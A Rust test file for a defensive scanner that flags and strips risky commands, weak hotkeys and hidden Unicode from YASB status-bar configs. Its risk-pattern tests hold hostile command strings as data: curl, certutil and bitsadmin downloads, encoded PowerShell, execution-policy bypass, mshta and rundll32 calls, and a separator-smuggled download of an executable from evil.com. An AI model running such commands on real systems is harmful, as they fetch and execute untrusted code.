//! Tests of L4's first part: YASB's tokenizer, the verb and argument
//! rules, named actions, keys, risk patterns, and stripping.

use super::*;
use crate::pack::yaml;

const CLOCK: &str = "yasb.clock.ClockWidget";

fn tree(src: &str) -> Node {
    yaml::read(src.as_bytes()).expect("yaml")
}

fn s(v: &[&str]) -> Vec<String> {
    v.iter().map(|x| (*x).to_owned()).collect()
}

#[test]
fn tokens_follow_yasb() {
    assert_eq!(tokens("exec"), s(&["exec"]));
    assert_eq!(tokens("\"exec\""), s(&["\"exec\""]), "no space: kept whole");
    assert_eq!(tokens("exec notepad"), s(&["exec", "notepad"]));
    assert_eq!(tokens("  exec   a  "), s(&["exec", "a"]));
    assert_eq!(tokens("exec \"a b\" c"), s(&["exec", "a b", "c"]));
    assert_eq!(tokens("\"exec\" calc"), s(&["exec", "calc"]));
    assert_eq!(
        tokens("exec \"\"x\" y"),
        s(&["exec", "x", "y"]),
        "lazy match"
    );
    assert_eq!(
        tokens("exec \"open"),
        s(&["exec", "open"]),
        "no closing quote"
    );
    assert_eq!(tokens("exec a\"b c\""), s(&["exec", "a\"b", "c"]));
    assert_eq!(
        tokens("exec \"\n\" x"),
        s(&["exec", "\n", "x"]),
        "newline right after the quote"
    );
    assert_eq!(tokens("exec \"a\nb\" x"), s(&["exec", "a\nb", "x"]));
    assert_eq!(
        tokens("a\tb c"),
        s(&["a\tb", "c"]),
        "a tab is not a separator"
    );
    assert_eq!(verb("exec notepad"), "exec");
    assert_eq!(verb(" "), "");
}

#[test]
fn verbs_are_checked_per_type() {
    assert_eq!(classify(CLOCK, "toggle_label"), Class::Allowed);
    assert_eq!(classify(CLOCK, "default"), Class::Allowed);
    assert_eq!(classify(CLOCK, "do_nothing"), Class::Allowed);
    assert_eq!(
        classify(CLOCK, "toggle_window"),
        Class::Strip(Kind::Action),
        "taskbar's verb"
    );
    assert_eq!(
        classify("yasb.taskbar.TaskbarWidget", "toggle_window"),
        Class::Allowed
    );
    assert_eq!(
        classify("yasb.unknown.Widget", "toggle_label"),
        Class::Strip(Kind::Action)
    );
    assert_eq!(classify(CLOCK, "exec notepad"), Class::Strip(Kind::Command));
    assert_eq!(classify(CLOCK, "exec"), Class::Strip(Kind::Command));
    assert_eq!(classify(CLOCK, "exec_custom"), Class::Strip(Kind::Command));
    let media = "yasb.media.MediaWidget";
    assert_eq!(
        classify(media, "open_media_source"),
        Class::Strip(Kind::Open)
    );
    assert_eq!(classify(CLOCK, "open_cgm"), Class::Strip(Kind::Open));
    let bin = "yasb.recycle_bin.RecycleBinWidget";
    assert_eq!(classify(bin, "empty_bin"), Class::Strip(Kind::Action));
    assert_eq!(
        classify(bin, "open_bin"),
        Class::Allowed,
        "fixed code (user, 2026-12-23)"
    );
    let tb = "yasb.taskbar.TaskbarWidget";
    assert_eq!(classify(tb, "close_app"), Class::Strip(Kind::Action));
    let wd = "yasb.windows_desktops.WorkspaceWidget";
    assert_eq!(classify(wd, "delete_desktop"), Class::Strip(Kind::Action));
    assert_eq!(classify(wd, "move_window_here"), Class::Strip(Kind::Action));
    assert_eq!(
        classify("yasb.obs.ObsWidget", "start_stream"),
        Class::Strip(Kind::Action)
    );
    let kl = "komorebi.active_layout.ActiveLayoutWidget";
    assert_eq!(classify(kl, "toggle_monocle"), Class::Allowed);
}

#[test]
fn arguments_only_in_allowed_shapes() {
    let wd = "yasb.windows_desktops.WorkspaceWidget";
    assert_eq!(classify(wd, "switch_desktop 2"), Class::Allowed);
    assert_eq!(classify(wd, "switch_desktop 12"), Class::Allowed);
    assert_eq!(
        classify(wd, "switch_desktop 123"),
        Class::Strip(Kind::Action)
    );
    assert_eq!(classify(wd, "switch_desktop x"), Class::Strip(Kind::Action));
    assert_eq!(
        classify(wd, "switch_desktop \"\""),
        Class::Strip(Kind::Action)
    );
    assert_eq!(
        classify(wd, "switch_desktop 1 2"),
        Class::Strip(Kind::Action)
    );
    assert_eq!(
        classify(wd, "switch_desktop -1"),
        Class::Strip(Kind::Action)
    );
    assert_eq!(
        classify(CLOCK, "switch_desktop 2"),
        Class::Strip(Kind::Action),
        "not clock's"
    );
    for ty in [
        "yasb.weather.WeatherWidget",
        "yasb.open_meteo.OpenMeteoWidget",
    ] {
        assert_eq!(classify(ty, "update_label hot_day-2"), Class::Allowed);
        assert_eq!(classify(ty, "update_label a;b"), Class::Strip(Kind::Action));
        assert_eq!(
            classify(ty, "update_label \"\""),
            Class::Strip(Kind::Action)
        );
    }
    assert_eq!(
        classify(CLOCK, "update_label x"),
        Class::Strip(Kind::Action)
    );
    assert_eq!(
        classify(CLOCK, "toggle_label x"),
        Class::Strip(Kind::Action)
    );
    let wp = "yasb.wallpapers.WallpapersWidget";
    assert_eq!(classify(wp, "change_wallpaper"), Class::Allowed);
    assert_eq!(
        classify(wp, "change_wallpaper C:\\x.png"),
        Class::Strip(Kind::Command)
    );
}

#[test]
fn named_actions_match_exactly() {
    let n = |x: &str| named(&tokens(x));
    assert_eq!(n("exec start_menu").as_deref(), Some("exec start_menu"));
    assert_eq!(n("exec Start_Menu"), None, "keystroke names are exact");
    assert_eq!(n("exec start_menu x"), None);
    assert_eq!(n("exec taskmgr").as_deref(), Some("exec taskmgr"));
    assert_eq!(n("exec Taskmgr.exe").as_deref(), Some("exec taskmgr"));
    assert_eq!(
        n("exec cmd.exe /C Taskmgr").as_deref(),
        Some("exec taskmgr")
    );
    assert_eq!(n("exec cmd /c taskmgr /x"), None);
    assert_eq!(n("exec powershell /c taskmgr"), None);
    assert_eq!(n("exec cmd /k taskmgr"), None);
    assert_eq!(
        n("exec CMD /c START ms-settings:display").as_deref(),
        Some("exec cmd /c start ms-settings:display")
    );
    assert_eq!(n("exec cmd /c start ms-settings:"), None);
    assert_eq!(
        n("exec cmd /c start ms-settings:network-wifi2").as_deref(),
        Some("exec cmd /c start ms-settings:network-wifi2")
    );
    assert_eq!(n("exec powershell /c start ms-settings:display"), None);
    assert_eq!(n("exec cmd /c start ms-settings:a&calc"), None);
    assert_eq!(n("exec cmd /c start ms-settings:Display"), None);
    assert_eq!(n("exec cmd /c start https://x"), None);
    assert_eq!(n("exec cmd /c open ms-settings:display"), None);
    assert_eq!(n("exec explorer C:\\"), None);
    assert_eq!(
        classify(CLOCK, "exec  taskmgr"),
        Class::Named("exec taskmgr".to_owned())
    );
}

#[test]
fn keys_need_a_strong_modifier() {
    let k = |x: &str| strong(&key_set(x));
    assert!(k("win+k"));
    assert!(k("Ctrl+Alt+K"));
    assert!(k("alt+shift+k"));
    assert!(!k("ctrl+k"));
    assert!(!k("ctrl+shift+k"));
    assert!(!k("alt+k"));
    assert!(!k("k"));
    assert!(!k(""));
    assert_eq!(key_set(" Win + L "), key_set("l+win"));
}

#[test]
fn risk_patterns() {
    let r = |x: &str| risk(x).1;
    assert!(r("exec notepad").is_empty());
    assert_eq!(risk("exec notepad").0, Risk::Normal);
    assert_eq!(risk("exec curl x").0, Risk::High);
    for d in [
        "exec start https://x",
        "exec start http://x",
        "exec curl x",
        "exec C:\\bin\\wget.exe x",
        "exec iwr x",
        "exec powershell Invoke-WebRequest x",
        "exec bitsadmin /transfer",
        "exec certutil -urlcache -f x",
        "exec powershell Start-BitsTransfer x",
    ] {
        assert_eq!(r(d), ["download"], "{d}");
    }
    assert!(r("exec certutil -hashfile x").is_empty());
    for e in [
        "exec powershell -enc AAAA",
        "exec powershell -e AAAA",
        "exec powershell /EncodedCommand AAAA",
        "exec powershell -ec AAAA",
        "exec powershell [Convert]::FromBase64String(x)",
    ] {
        assert_eq!(r(e), ["encoded-powershell"], "{e}");
    }
    assert!(
        r("exec powershell -exit").is_empty(),
        "not a prefix of -encodedcommand"
    );
    assert!(r("exec x -").is_empty());
    assert_eq!(
        r("exec powershell -ExecutionPolicy Bypass x"),
        ["execution-policy-bypass"]
    );
    assert_eq!(
        r("exec powershell -ep unrestricted x"),
        ["execution-policy-bypass"]
    );
    assert_eq!(
        r("exec powershell -ex bypass x"),
        ["execution-policy-bypass"]
    );
    assert!(r("exec powershell -x bypass").is_empty());
    assert!(r("exec powershell -ExecutionPolicy RemoteSigned").is_empty());
    for h in [
        "mshta x",
        "wscript x",
        "cscript x",
        "rundll32 x",
        "C:\\Windows\\regsvr32.exe x",
    ] {
        assert_eq!(r(&format!("exec {h}")), ["script-host"], "{h}");
    }
    assert_eq!(r("exec echo %APPDATA%"), ["env-expansion"]);
    assert_eq!(r("exec echo %_x1%"), ["env-expansion"]);
    assert!(r("exec echo 100% sure %").is_empty());
    assert!(r("exec echo %1x%").is_empty());
    assert!(r("exec echo %%").is_empty());
    assert!(r("exec echo %A").is_empty());
    assert!(
        r("exec echo 100% sure %abc").is_empty(),
        "the last part is not enclosed"
    );
    assert_eq!(r("exec a\u{202E}b"), ["hidden-characters"]);
    for c in [
        '\u{200B}', '\u{200F}', '\u{202A}', '\u{2066}', '\u{2069}', '\u{FEFF}', '\u{061C}',
    ] {
        assert!(hidden(c), "{c:?}");
    }
    assert!(!hidden('\u{2070}') && !hidden('\u{2065}') && !hidden('a'));
    assert_eq!(
        r("exec mshta https://x"),
        ["download", "script-host"],
        "every match is listed"
    );
}

#[test]
fn display_escapes_hidden_and_control_characters() {
    assert_eq!(display("a\u{202E}b\tc"), "a\\u{202E}b\\u{9}c");
    assert_eq!(display("plain é"), "plain é");
}

const CFG: &str = "\
debug: true
komorebi:
  start_command: \"komorebic start\"
  stop_command: \"\"
  other: 1
widgets:
  w:
    type: yasb.clock.ClockWidget
    options:
      callbacks:
        on_left: \"exec notepad\"
        on_middle: \"toggle_label\"
        on_right: \"exec cmd /c taskmgr\"
        other: \"exec x\"
      keybindings:
        - keys: \"ctrl+k\"
          action: \"toggle_label\"
        - keys: \"alt+tab\"
          action: \"toggle_label\"
        - keys: \"win+alt+n\"
          action: \"exec notepad\"
        - keys: \"win+alt+m\"
          action: \"toggle_label\"
        - keys: \"win+alt+t\"
          action: \"exec taskmgr\"
";

#[test]
fn check_finds_and_rewrites() {
    let mut root = tree(CFG);
    let found = check(&mut root);
    let rules: Vec<(&str, &str)> = found
        .hits
        .iter()
        .map(|h| (h.rule, h.path.as_str()))
        .collect();
    assert_eq!(
        rules,
        [
            ("L4-001", "debug"),
            ("L4-003", "komorebi.start_command"),
            ("L4-012", "widgets.w.options.callbacks.on_left"),
            ("L4-011", "widgets.w.options.callbacks.on_right"),
            ("L4-014", "widgets.w.options.keybindings[0]"),
            ("L4-015", "widgets.w.options.keybindings[1]"),
            ("L4-013", "widgets.w.options.keybindings[2].action"),
            ("L4-011", "widgets.w.options.keybindings[4].action"),
        ]
    );
    let triggers: Vec<&str> = found.commands.iter().map(|c| c.trigger.as_str()).collect();
    assert_eq!(triggers, ["tray-menu", "click-left", "hotkey win+alt+n"]);
    let c = &found.commands[1];
    assert_eq!(c.widget, Some(("w".to_owned(), CLOCK.to_owned())));
    assert_eq!((c.line, c.column, c.raw.as_str()), (11, 18, "exec notepad"));
    assert_eq!(found.commands[0].widget, None);
    assert_eq!(found.commands[2].effect, Effect::BindingRemoved);
    // Removes and named rewrites are in the tree both outputs start from.
    let Value::Map(top) = &root.value else {
        panic!()
    };
    let keys: Vec<&str> = top.iter().map(|(k, _)| k.as_str()).collect();
    assert_eq!(keys, ["komorebi", "widgets", "update_check"]);
    assert_eq!(top[2].1.value, Value::Bool(false));
    let w = &map(&top[1].1)[0].1;
    let opts = get(map(w), "options").expect("options");
    let cbs = get(map(opts), "callbacks").expect("callbacks");
    let right = get(map(cbs), "on_right").expect("on_right");
    assert_eq!(right.value, Value::Str("exec taskmgr".to_owned()));
    let Some(Node {
        value: Value::Seq(kb),
        ..
    }) = get(map(opts), "keybindings")
    else {
        panic!()
    };
    assert_eq!(kb.len(), 3, "the weak and the reserved ones are gone");
    assert_eq!(action(&kb[2]), Some("exec taskmgr"));
}

#[test]
fn strip_neutralizes_what_check_listed() {
    let mut root = tree(CFG);
    check(&mut root);
    let mut without = root.clone();
    strip(&mut without);
    let Value::Map(top) = &without.value else {
        panic!()
    };
    let komorebi = map(&top[0].1);
    let keys: Vec<&str> = komorebi.iter().map(|(k, _)| k.as_str()).collect();
    assert_eq!(
        keys,
        ["stop_command", "other"],
        "an empty command is not one"
    );
    let w = &map(&top[1].1)[0].1;
    let opts = get(map(w), "options").expect("options");
    let cbs = map(get(map(opts), "callbacks").expect("callbacks"));
    let vals: Vec<&Value> = cbs.iter().map(|(_, v)| &v.value).collect();
    let st = |x: &str| Value::Str(x.to_owned());
    assert_eq!(
        vals,
        [
            &st("do_nothing"),
            &st("toggle_label"),
            &st("exec taskmgr"),
            &st("exec x")
        ],
        "only on_* keys are callbacks"
    );
    let Some(Node {
        value: Value::Seq(kb),
        ..
    }) = get(map(opts), "keybindings")
    else {
        panic!()
    };
    let actions: Vec<Option<&str>> = kb.iter().map(action).collect();
    assert_eq!(actions, [Some("toggle_label"), Some("exec taskmgr")]);
    // Stripping again changes nothing.
    let mut again = without.clone();
    strip(&mut again);
    assert_eq!(again, without);
}

#[test]
fn update_check_is_written_false() {
    let mut root = tree("widgets: {}\n");
    let found = check(&mut root);
    assert!(found.hits.is_empty());
    let Value::Map(top) = &root.value else {
        panic!()
    };
    assert_eq!(
        top[1],
        (
            "update_check".to_owned(),
            Node {
                value: Value::Bool(false),
                line: 1,
                column: 1
            }
        )
    );
    let mut root = tree("update_check: false\nwidgets: {}\n");
    assert!(check(&mut root).hits.is_empty(), "false gets no note");
}

#[test]
fn odd_shapes_are_left_alone() {
    for src in [
        "widgets: 5\n",
        "widgets:\n  w: 5\n",
        "widgets:\n  w:\n    options: {}\n",
        "widgets:\n  w:\n    type: 5\n",
        "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options: 5\n",
        "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options:\n      callbacks: 5\n      keybindings: 5\n",
        "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options:\n      callbacks:\n        on_left: 5\n      keybindings:\n        - 5\n        - keys: \"win+k\"\n          action: 5\n        - keys: \"win+j\"\n",
        "komorebi: 5\n",
        "komorebi:\n  start_command: 5\n",
    ] {
        let mut root = tree(src);
        let found = check(&mut root);
        assert!(found.commands.is_empty(), "{src}");
        let mut without = root.clone();
        strip(&mut without);
        assert_eq!(without, root, "{src}");
    }
    // A binding with no keys is weak.
    let mut root = tree(
        "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options:\n      keybindings:\n        - action: \"exec x\"\n",
    );
    let found = check(&mut root);
    assert_eq!(found.hits[0].rule, "L4-014");
    assert!(found.commands.is_empty());
}

#[test]
fn the_verb_table_has_every_widget_type() {
    let table: BTreeMap<String, Vec<String>> = serde_json::from_str(VERBS).expect("json");
    assert_eq!(table.len(), 59);
    assert!(table.values().all(|v| {
        ["default", "do_nothing", "exec"]
            .iter()
            .all(|b| v.iter().any(|x| x == b))
    }));
}

/// PR 14 review finding 1: keys are read as YASB's `parse_hotkey` reads
/// them, so a reserved shortcut can't hide behind an alias or an empty part.
#[test]
fn reserved_keys_see_through_aliases_and_empty_parts() {
    for keys in [
        "win++d",
        "win+d+",
        "win+windows+d",
        "win+meta+v",
        "super+l",
        "Control+Alt+Delete+",
    ] {
        assert!(
            RESERVED.iter().any(|r| key_set(r) == key_set(keys)),
            "{keys}"
        );
    }
    assert!(strong(&key_set("windows+k")) && strong(&key_set("control+alt+k")));
    // A key YASB would upper-case into something else is refused.
    let src = "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options:\n      keybindings:\n        - keys: \"win+\u{17F}\"\n          action: \"toggle_label\"\n";
    let mut root = tree(src);
    assert_eq!(check(&mut root).hits[0].rule, "L4-014");
}

/// PR 14 review finding 3: shell separators and quotes don't hide a pattern.
#[test]
fn risk_sees_through_shell_separators() {
    assert_eq!(
        risk("exec cmd /c echo&curl evil.com -o a.exe").1,
        ["download"]
    );
    assert_eq!(risk("exec cmd /c x&mshta a.hta").1, ["script-host"]);
    assert_eq!(risk("exec cmd /c (wget x)").1, ["download"]);
    assert_eq!(risk("exec cmd /c a|rundll32 x").1, ["script-host"]);
    assert_eq!(
        risk("exec powershell -ExecutionPolicy \"Bypass\" x.ps1").1,
        ["execution-policy-bypass"]
    );
}

/// PR 14 review finding 4: more invisible characters are shown and tagged,
/// and the trigger is shown escaped too.
#[test]
fn more_invisible_characters_are_hidden() {
    for c in ['\u{AD}', '\u{2060}', '\u{2064}', '\u{E0000}', '\u{E007F}'] {
        assert!(hidden(c), "{c:?}");
        assert!(display(&format!("a{c}")).contains("\\u{"), "{c:?}");
    }
    assert!(!hidden('\u{2065}') || hidden('\u{2066}'));
    assert!(!hidden('\u{E0080}') && !hidden('\u{DFFFF}'));
    let src = "widgets:\n  w:\n    type: yasb.clock.ClockWidget\n    options:\n      keybindings:\n        - keys: \"win+\u{202E}k\"\n          action: \"exec x\"\n";
    let mut root = tree(src);
    let found = check(&mut root);
    assert_eq!(
        found.hits[0].rule, "L4-014",
        "a non-ASCII key is refused first"
    );
}

/// PR 14 review finding 2: a literal `\u{` in a command is shown with its
/// backslash doubled, so it can't look like an escaped character.
#[test]
fn display_keeps_a_literal_escape_apart() {
    assert_eq!(display("hi\\u{A}x"), "hi\\\\u{A}x");
    assert_eq!(display("hi\nx"), "hi\\u{A}x");
    assert_ne!(display("hi\\u{A}x"), display("hi\nx"));
    assert_eq!(
        display("C:\\bin\\x.exe"),
        "C:\\bin\\x.exe",
        "paths stay readable"
    );
}
